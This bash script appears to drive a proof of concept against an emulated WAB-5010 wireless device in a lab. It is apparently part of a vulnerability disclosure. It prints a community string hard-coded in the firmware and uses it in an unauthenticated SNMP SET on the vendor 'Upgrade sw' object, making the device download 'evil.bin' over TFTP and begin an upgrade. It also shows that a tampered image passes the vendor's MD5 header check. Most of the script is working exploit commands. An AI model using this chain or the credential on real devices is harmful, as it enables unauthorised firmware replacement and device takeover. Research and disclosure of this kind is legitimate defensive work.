#!/bin/bash
# final_run.sh <log_dir> [remote-file]  -- drives ONE booted emulated WAB-5010 (started with poc/emu/run_vm.sh)
# through the B14-22 proof of concept and records every command with its verbatim output in <log_dir>.
#
#   [A] the SNMP agent exactly as the vendor init started it (process, generated snmpd.conf, UDP socket)
#   [B] SNMP GETs from the "attacker" side: standard communities vs. the hard-coded one; the vendor objects
#   [C] lab preparations inside the guest (all in C_prep.txt): console capture of the upgrade log and a process
#       watcher; the board name (the Malta kernel does not report the CUS227 machine string)
#   [D] ONE SNMP SET with the community from the firmware (no account, no session) on the vendor "Upgrade sw" object
#   [E] what the device did afterwards (TFTP download, processes started by the vendor code, upgrade log)
#   [F] the vendor's own image gate (sbin/sysupgrade -> platform_check_image) run on the downloaded file
set -uo pipefail
RD="$(cd "$(dirname "$0")/../.." && pwd)"
O="${1:?log dir}"; FILE="${2:-evil.bin}"; mkdir -p "$O"
g() { python3 "$RD/poc/emu/vmcmd.py" g "$1" "${2:-30}"; }      # one command in the guest (serial console)
h() { python3 "$RD/poc/emu/vmcmd.py" h "$1" "${2:-60}"; }      # one command on the host side of the VM namespace
POC="python3 $RD/poc/poc_snmp_upgrade.py -H 127.0.0.1 -p 1161 -v 2c"
s() { h "$POC $*"; }        # every SNMP request is sent from inside the VM network namespace (the forwarded port lives there)
ENT=1.3.6.1.4.1.33980.100.1.9
WATCH='L=""; while :; do C="$(ps | grep -E "tf[t]p|upgrad[e]|sysupgrad[e]|mt[d] |dd b[s]|reboo[t] -f" | grep -v grep)"; if [ "$C" != "$L" ]; then echo "== watcher $(cut -d. -f1 /proc/uptime)s"; echo "$C"; L="$C"; fi; done'

echo "== [A] agent as started by the vendor init (etc/rc.d/S65sysconfig -> /bin/systemconf --init)" | tee "$O/A_agent.txt"
{ g 'ps | grep "[s]nmpd" | cut -c1-100'
  g 'cat /var/run/snmpd.conf'
  g 'netstat -lnup 2>/dev/null | grep -E "snmpd|:161 "'
  g 'ls -la /etc/rc.d/S65sysconfig; sed -n "12,19p" /etc/init.d/sysconfig'
  g 'ls /proc/mtd /etc/fw_env.config 2>&1 | cut -c1-60'      # QEMU has no flash
} 2>&1 | tee -a "$O/A_agent.txt"

echo "== [B] SNMP requests from the network (host side of the VM namespace)" | tee "$O/B_snmp.txt"
{ n=0; until s -c a1sev5y7c39k -t 2 get 1.3.6.1.2.1.1.3.0 | grep -q "error-status=0"; do
    n=$((n+1)); [ $n -ge 45 ] && { echo "agent does not answer"; break; }; sleep 3; done
  echo "# (waited $((n*3)) s until the agent answered)"
  for c in public private; do
    echo "### GET sysDescr.0 with the standard community '$c'"
    s -c "$c" -t 2 get 1.3.6.1.2.1.1.1.0; echo "rc=$?"
  done
  echo "### GET sysDescr.0 + sysObjectID.0 with the community hard-coded in the firmware"
  s -c a1sev5y7c39k -t 2 get 1.3.6.1.2.1.1.1.0 1.3.6.1.2.1.1.2.0; echo "rc=$?"
  echo "### SNMPv1, same community"
  s -v 1 -c a1sev5y7c39k -t 2 get 1.3.6.1.2.1.1.5.0; echo "rc=$?"
  echo "### vendor objects .100.1.9.1-5.0 (.2 = \"Upgrade sw\": remote file name, OCTET STRING, writable)"
  s -c a1sev5y7c39k -t 2 get $ENT.1.0 $ENT.2.0 $ENT.3.0 $ENT.4.0 $ENT.5.0; echo "rc=$?"
  echo "### vendor scalars .100.1.1.1.1.{2,19,62}.1: product, firmware version, web user name"
  s -c a1sev5y7c39k -t 2 get 1.3.6.1.4.1.33980.100.1.1.1.1.2.1 1.3.6.1.4.1.33980.100.1.1.1.1.19.1 1.3.6.1.4.1.33980.100.1.1.1.1.62.1; echo "rc=$?"
} 2>&1 | tee -a "$O/B_snmp.txt"

echo "== [C] lab preparations inside the guest (vendor files are not modified)" | tee "$O/C_prep.txt"
{
  g 'for p in $(ps | grep "lab/ash -c" | grep -v grep | awk "{print \$1}"); do kill $p 2>/dev/null; done; echo cus227 > /tmp/sysinfo/board_name; echo "board_name=$(cat /tmp/sysinfo/board_name)  (lib/ar71xx.sh:223-224 maps the CUS227 machine string to cus227; the Malta kernel reports no such board)"'
  g 'rm -f /tmp/upgrade.log; ln -s /dev/console /tmp/upgrade.log; echo "/tmp/upgrade.log -> $(readlink /tmp/upgrade.log)   (usr/sbin/sysupgrade.sh:29 writes the upgrade log there)"'
  g '/lab/ash -c '"'"'$WATCH'"'"' >/dev/console 2>&1 & sleep 1; echo "watcher: $(ps | grep -c "[/]lab/ash -c L=") started"'
} 2>&1 | tee -a "$O/C_prep.txt"

echo "== [D] the attack: ONE SNMP SET (community from the firmware, no account, no session)" | tee "$O/D_set.txt"
{ echo "# $POC -c a1sev5y7c39k set $ENT.2.0=s:$FILE"; date '+%F %T'
  s -c a1sev5y7c39k -t 6 -r 0 set "$ENT.2.0=s:$FILE"; echo "rc=$?"; date '+%F %T'
} 2>&1 | tee -a "$O/D_set.txt"

echo "== [E] observation inside the guest" | tee "$O/E_observe.txt"
{ quiet=0
  for i in $(seq 1 60); do
    sleep 5
    S=$(g 'F=/var/downsw.bin; echo "t=$(cut -d. -f1 /proc/uptime)s downsw.bin=$( [ -e $F ] && echo "$(wc -c < $F) bytes" || echo absent)"; ps | grep -E "tf[t]p|upgrad[e]|sysupgrad[e]|mt[d] |dd b[s]" | cut -c1-120' 20) || { echo "(guest stopped answering)"; break; }
    echo "$S" | grep -v "^\[rc=0\] *$\|^$"
    if [ "$(echo "$S" | grep -c "upgrad\|tftp\|mtd \|dd bs")" = 0 ]; then quiet=$((quiet+1)); else quiet=0; fi
    [ $quiet -ge 3 ] && [ "$(echo "$S" | grep -c absent)" = 0 ] && break
  done
  g 'md5sum /var/downsw.bin 2>&1; cut -c1-16 /var/downsw.bin; echo " <- header (MD5 hex) of /var/downsw.bin"; cat /var/run/snmpd.conf | grep -c community; ps | grep "[s]nmpd" | cut -c1-70' 60
} 2>&1 | tee -a "$O/E_observe.txt"

echo "== [F] the vendor image gate (sbin/sysupgrade -> lib/upgrade/platform.sh, board cus227) on the downloaded file" | tee "$O/F_gate.txt"
{ echo "### F1: unmodified environment (QEMU has no /proc/mtd)"
  g 'cd /; export ARGC=1 VERBOSE=1; . /lib/functions.sh; include /lib/upgrade; echo "board=$(ar71xx_board_name)"; platform_check_image /var/downsw.bin; echo "rc=$?"' 90
  echo "### F2: same function, with a stand-in for the flash read (lib/ar71xx.sh:10-21): the first two bytes of a shipped \"firmware\" partition are 68 73 ('hs', SquashFS magic)"
  g 'cd /; export ARGC=1 VERBOSE=1; . /lib/functions.sh; include /lib/upgrade; ar71xx_get_mtd_offset_size_format() { echo 6873; }; platform_check_image /var/downsw.bin; echo "rc=$?"' 90
  echo "### F3: one payload byte flipped, header MD5 left untouched (what the check can see)"
  g 'cd /; export ARGC=1 VERBOSE=1; . /lib/functions.sh; include /lib/upgrade; cp /var/downsw.bin /tmp/tampered.bin; printf "\\x58" | dd of=/tmp/tampered.bin bs=1 seek=1048576 conv=notrunc 2>/dev/null; ar71xx_get_mtd_offset_size_format() { echo 6873; }; platform_check_image /tmp/tampered.bin; echo "rc=$?"; rm -f /tmp/tampered.bin' 120
} 2>&1 | tee -a "$O/F_gate.txt"

echo "== host-side console log of the VM: $(wc -l < "$RD/_work/emu.out/console.log") lines; serial log: $(wc -l < "$RD/_work/emu.out/serial.log") lines"
grep -n -i "watcher\|tftp\|upgrade\|sysupgrade\|mtd \|Image check\|Sending\|dd bs" "$RD/_work/emu.out/console.log" | tr -d '\r' | cut -c1-200 > "$O/console_extract.txt" || true
echo "== console extract written to $O/console_extract.txt ($(wc -l < "$O/console_extract.txt") lines)"
